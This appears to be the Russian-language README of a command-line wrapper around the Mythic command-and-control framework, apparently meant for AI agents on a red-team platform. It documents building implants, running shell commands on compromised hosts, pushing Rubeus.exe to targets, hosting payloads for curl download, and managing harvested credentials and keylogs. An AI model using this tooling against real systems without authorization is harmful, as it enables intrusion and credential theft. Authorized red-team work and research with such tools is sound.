# mythic-management

Единственный инструмент работы с экземпляром Mythic проекта: сборка и проверка нагрузок, слушатели,
маяки и задачи по ним, собранное с узлов, учётные данные, операция, операторы, отчёты, метки, триггеры.

Один файл на стандартной библиотеке Python — без зависимостей. Экземпляр Mythic у каждого проекта свой: платформа поднимает его, когда задаче агента нужен Mythic, и кладёт агенту в под файл `/etc/mythic-management/credentials`
(адрес панели, учётную запись, узел и порты слушателей). Инструмент читает этот файл сам, в командах
передавать ничего не нужно. Приоритет: флаг > переменная окружения > файл.

## Использование

```
mythic-management payload build --type poseidon --os linux --arch amd64 --output .   # нагрузка на слушатель проекта
mythic-management payload check d5e45a64-… --timeout 45                               # пробный запуск: вышел ли маяк на связь
mythic-management callback list                                                       # кто подключился
mythic-management shell 1 "id; hostname"                                              # команда на узле маяка
mythic-management upload 1 ./tool /tmp/tool                                           # файл на узел
mythic-management download 1 /etc/os-release --output .                               # файл с узла
mythic-management task create 1 ls --arg path=/etc --arg depth=0                      # команда с параметрами
mythic-management command params poseidon upload                                      # какие у команды параметры
mythic-management host add --profile http --payload <uuid> --url upd/<uuid> --alert   # нагрузка на слушателе: адрес, sha256
mythic-management host add --profile http --file ./tool --url tools/<uuid>            # свой файл на слушателе
mythic-management host list                                                           # что размещено и по каким адресам
mythic-management tool push 3 Windows/Rubeus.exe 'C:\Windows\Temp\r.exe'      # файл из набора — на узел маяка
mythic-management profile params http                                                 # какие параметры у профиля
mythic-management attack add 12 T1059.004                                             # техника MITRE у задачи
mythic-management tag add --type "Домен контроллер" --callback 3 --source recon       # метка на маяке
```

Полный перечень команд — `mythic-management --help` и `mythic-management <группа> --help`.

Вывод — JSON-конверт `{"ok", "action", "data", "error"}`, код возврата 0 или 1. Маяки, задачи, файлы
и артефакты обозначаются теми номерами, что и в панели. `--timeout N` (по умолчанию 120) — сколько
секунд ждать сборку нагрузки или задачу, `--no-wait` — вернуть номер задачи сразу. Общие флаги
(`--config`, `--host`, `--port`, `--username`, `--password`, `--no-ssl`, `--timeout`) понимаются в любом
месте команды; у команды с флагом того же имени (`--host` у `payload host-add`, `--username` у
`operator add`) флаг остаётся её.

`mythic-management payload build` сам подставляет адрес и порт обратного вызова по выбранному слушателю
(`ws://<узел>` у websocket, `http://<узел>` у http): без схемы в адресе нагрузка собирается, но на
связь не выходит — молча перебирает подключение. Адрес без схемы в `--c2 callback_host` дописывается
схемой профиля, порт, не совпадающий со слушателем, — ошибка. `payload check <uuid>` запускает
собранную нагрузку в контейнере инструмента и отвечает, зарегистрировался ли маяк (ждёт до
`--timeout`, пробный маяк снимается); нагрузка под другую ОС или архитектуру не запускается.

Списки маяков, задач и собранного показывают операцию, открытую учётной записи: `operation list`
показывает открытую, `operation use <номер>` открывает другую.

## Состав

Сверен с полным перечнем операций панели 3.4 (интроспекция GraphQL: 70 таблиц, 17 запросов,
179 мутаций); что не вынесено в команды — в разделе «Покрытие операций панели».

| Группа | Команды |
|---|---|
| `status` | панель, учётная запись, операция, слушатели, типы нагрузок |
| `profile` | `list`, `params <профиль>`, `file-list`, `file-read`, `file-write`, `file-remove` — файлы в контейнере профиля, `instance-list`, `instance-add`, `instance-import`, `instance-remove` — наборы параметров, `export <маяк>`, `import` — конфигурация маяка для переноса |
| `agent-type` | `list`, `info <тип>` |
| `command` | `list <тип>`, `params <тип> <команда>`, `loaded`, `load <маяк> <команда…>`, `unload <номер>`, `disable-list`, `disable-add`, `disable-remove` |
| `listener` | `list`, `start <профиль>`, `stop <профиль>` |
| `payload` | `build` (в том числе `--command` и `--command-group` — какие команды включить в нагрузку), `list`, `show`, `download`, `check` — пробный запуск на связь, `rebuild`, `remove`, `export`, `extra` — IOC, образец сообщения, проверки, шаги сборки, `host-list`, `host-add`, `host-remove` — где побывала нагрузка, `wrapper-list` |
| `callback` | `list`, `show`, `graph`, `link`, `unlink`, `remove`, `edit`, `create` — зарегистрировать вручную, `port-list`, `port-start`, `port-stop`, `port-check` — SOCKS и другие порты соединений |
| `task` | `create`, `list`, `output`, `artifact`, `comment`, `opsec-bypass`, `reissue`, `response-add` — вывод к задаче от имени оператора |
| `shell`, `upload`, `download` | частые действия одной строкой |
| `file` | `list`, `download`, `upload`, `preview` — прочитать без записи на диск, `update` — комментарий и имя, `tree` — файловое дерево узлов, `delete` — убрать файлы из панели |
| `artifact` | `list`, `add`, `resolve <номер>` |
| `credential` | `list`, `add`, `update`, `remove <номер>` |
| `keylog` | `list` |
| `tool` | `list` — файлы набора инструментов для захваченных узлов (его кладёт платформа в панель при подъёме экземпляра: путь внутри набора, размер, `sha256`), `push <маяк> <путь> <путь на узле>` — файл набора на узел через маяк, `host <путь> [--url tools/<имя>]` — файл набора на слушателе: узел скачивает сам по адресу из `urls`; для образа набора — `unpack <архив> <каталог> --archive-password` (архив репозитория набора: каждый zip с паролем становится файлом, панели не нужно) и `sync <каталог> [--ready-file] [--sleep-forever]` (положить файлы в панель и пометить путями набора; контейнер набора в поде Mythic делает это при старте) |
| `host` | `list` — размещённые файлы: адреса, размер, предупреждать ли при скачивании (`alert_on_download`), число скачиваний (`downloads`) и последнее (`last_download` — кто и когда скачал); `add` — разместить файл на слушателе (`--payload <uuid>` — файл нагрузки из панели, `--file` — файл на диске или agent_file_id), цель скачивает его одной командой (`curl -fsSL <адрес> -o <файл>`), ответ содержит `urls`, `served` (дождано: по адресу отдаётся уже новый файл), `sha256`, `size`; путь у каждого размещения новый; `remove` — убрать файл со слушателя по пути. Отдаёт не каждый профиль (http отдаёт). Размещённый файл живёт, пока жив экземпляр: панель помнит его и при каждом старте сервера профиля раздаёт заново |
| `token` | `api-list`, `api-create`, `api-remove` — токены API; `list`, `remove` — маркеры доступа узлов |
| `operation` | `show`, `list`, `create`, `use`, `update` — имя, баннер, канал, вебхук, завершить, удалить, `log-list`, `log-add`, `log-resolve` — журнал операции, `webhook-test` — сообщение вебхуку операции |
| `operator` | `list`, `add`, `status` — включить, назначить админом, удалить, `password`, `preferences`, `secrets`, `member-list`, `member-add`, `member-remove` |
| `tagtype` | `list`, `add`, `remove`, `import` |
| `tag` | `list`, `add`, `remove` — на маяке, задаче, нагрузке, учётных данных, файле, кейлоге, записи файлового дерева, выводе задачи, артефакте или ссылке |
| `report` | `generate` — html, json, markdown, pdf, plain, `list`, `download` |
| `attack` | `list`, `task`, `add <задача> <техника>`, `remove <номер привязки>` |
| `browser` | `container-list`, `script-list`, `script-add` — свой скрипт команды заменяется, `script-update`, `script-remove`, `export` — нужен контейнер особых браузеров |
| `setting` | `show`, `set` — правка вливается в текущие настройки |
| `eventing` | `list`, `show`, `run` — вручную или по объектам операции, `keyword`, `instance-list`, `instance-cancel`, `instance-retry`, `instance-run-again`, `step-retry`, `approval-list`, `approval-decide`, `update`, `export`, `verify`, `import` |
| `service` | `list`, `test-log <событие>`, `test-webhook <событие>` — сервисы-потребители: пробное сообщение уходит только при работающем сервисе, подписанном на событие |
| `invite` | `list`, `create`, `update` — ссылки-приглашения |
| `blocklist` | `remove` |
| `translation` | `list` |

## Покрытие операций панели

В команды вынесены все операции панели, которыми пользуется оператор. Остальное в панели есть,
но отдельным действием не является:

- чтение строки по ключу (`*_by_pk`) и агрегаты (`*_aggregate`) — те же данные дают списки
  с фильтрами, количество — длина списка;
- потоки (`*_stream`) — живые обновления интерфейса, инструмент выполняет одну команду;
- вспомогательные функции формы ввода команды: `dynamic_query_function`,
  `dynamicQueryBuildParameterFunction`, `typedarray_parse_function`, `download_bulk`,
  `getProfileOutput`, `meHook`, `getInviteLinks`;
- строки таблиц, у которых нет отдельной команды: `payloadcommand` (состав команд нагрузки —
  `payload show` и `payload build --command`), `browserscriptoperation` (в Mythic 3 не используется),
  `mythictree` (записи файлового дерева — `file tree`), `keylog`, `operatoroperation`
  (участники — `operator member-*`), `global_setting` (`setting set`), `operationeventlog`
  (`operation log-*`).

Запуск и остановка контейнеров типов нагрузок и трансляции панель через GraphQL не отдаёт.
Операция `createRandom` мёртвая: её GraphQL указывает на обработчик, которого в сервере 3.4 нет,
и интерфейс его не вызывает.

Известные особенности панели 3.4: `task reissue` (и мутация `reissue_task_handler`) не реализованы —
панель отвечает `Function not implemented`; проверки сервисов-потребителей (`service test-log`,
`service test-webhook`) без работающего подписанного сервиса панель ждёт полминуты и отказывает,
поэтому команда сначала проверяет подписку; задачу с запрещённой командой
(`command disable-add`) панель не находит, а не блокирует; OPSEC-проверка профиля http требует в
`callback_host` схему (`http://…`) — адрес без схемы она отклоняет словами про порт.

## Проверка

```
python3 -m unittest test_mythic_management    # без панели: чистые функции и клиент против заглушки
./smoke.sh /etc/mythic-management/credentials        # живьём против экземпляра: путь атаки от сборки до задач
./smoke.sh /etc/mythic-management/credentials 1      # то же с живым маяком: команды, порты, дерево, метки
```

Сценарий создаёт и убирает за собой тип метки, набор параметров профиля и отчёт; операторов,
токены и операции не трогает.

## Добавление в образ

В образ ставится один файл — с GitHub, по закреплённому коммиту (raw по коммиту неизменяем, это и есть
гарантия целостности текстового исходника). Нужен только `python3` (проверено на 3.11, 3.13 и 3.14) и `curl`; к PyPI
обращений нет, venv и зависимостей нет.

```dockerfile
ARG TOOLS_COMMIT=<коммит>
RUN curl -fsSL -o /usr/local/bin/mythic-management \
        "https://raw.githubusercontent.com/BAD-KARM4/mythic-management/${TOOLS_COMMIT}/mythic-management" \
    && chmod 0755 /usr/local/bin/mythic-management \
    && mythic-management --help >/dev/null
```
